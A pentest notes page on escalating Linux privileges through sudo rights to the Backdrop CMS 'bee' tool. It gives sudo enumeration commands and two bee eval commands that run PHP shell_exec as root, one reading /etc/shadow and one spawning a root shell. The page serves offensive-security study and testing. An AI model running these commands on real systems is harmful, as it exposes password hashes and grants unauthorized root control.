---
title: "Sudo bee Binary Abuse | Linux Privilege Escalation"
description: >-
  Sudo (bee Binary) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo bee

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (bee Binary)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples
### **Privilege Escalation with the Bee Binary**

We check the sudo privileges:

```bash
sudo -l
```

We can run **/usr/local/bin/bee** as root.

<figure><img src="../../.gitbook/assets/image (645).png" alt=""><figcaption></figcaption></figure>

**Bee Analysis**

{% hint style="info" %}
Bee is an administration tool for **Backdrop CMS**, similar to **Drush** for Drupal. It allows the execution of various commands.
{% endhint %}

`Usage: bee [global-options] [options] [arguments]`

<figure><img src="../../.gitbook/assets/image (646).png" alt=""><figcaption></figcaption></figure>

We identify the **eval** option, which allows execution of arbitrary PHP code.

<figure><img src="../../.gitbook/assets/image (647).png" alt=""><figcaption></figcaption></figure>

**Read /etc/shadow**

{% code overflow="wrap" %}
```bash
sudo /usr/local/bin/bee --root=/var/www/html eval 'echo shell_exec("cat /etc/shadow 2>&1");'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (649).png" alt=""><figcaption></figcaption></figure>

**Root Shell Obtained**

{% code overflow="wrap" %}
```bash
sudo /usr/local/bin/bee --root=/var/www/html eval 'shell_exec("/bin/bash -p");'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (650).png" alt=""><figcaption></figcaption></figure>
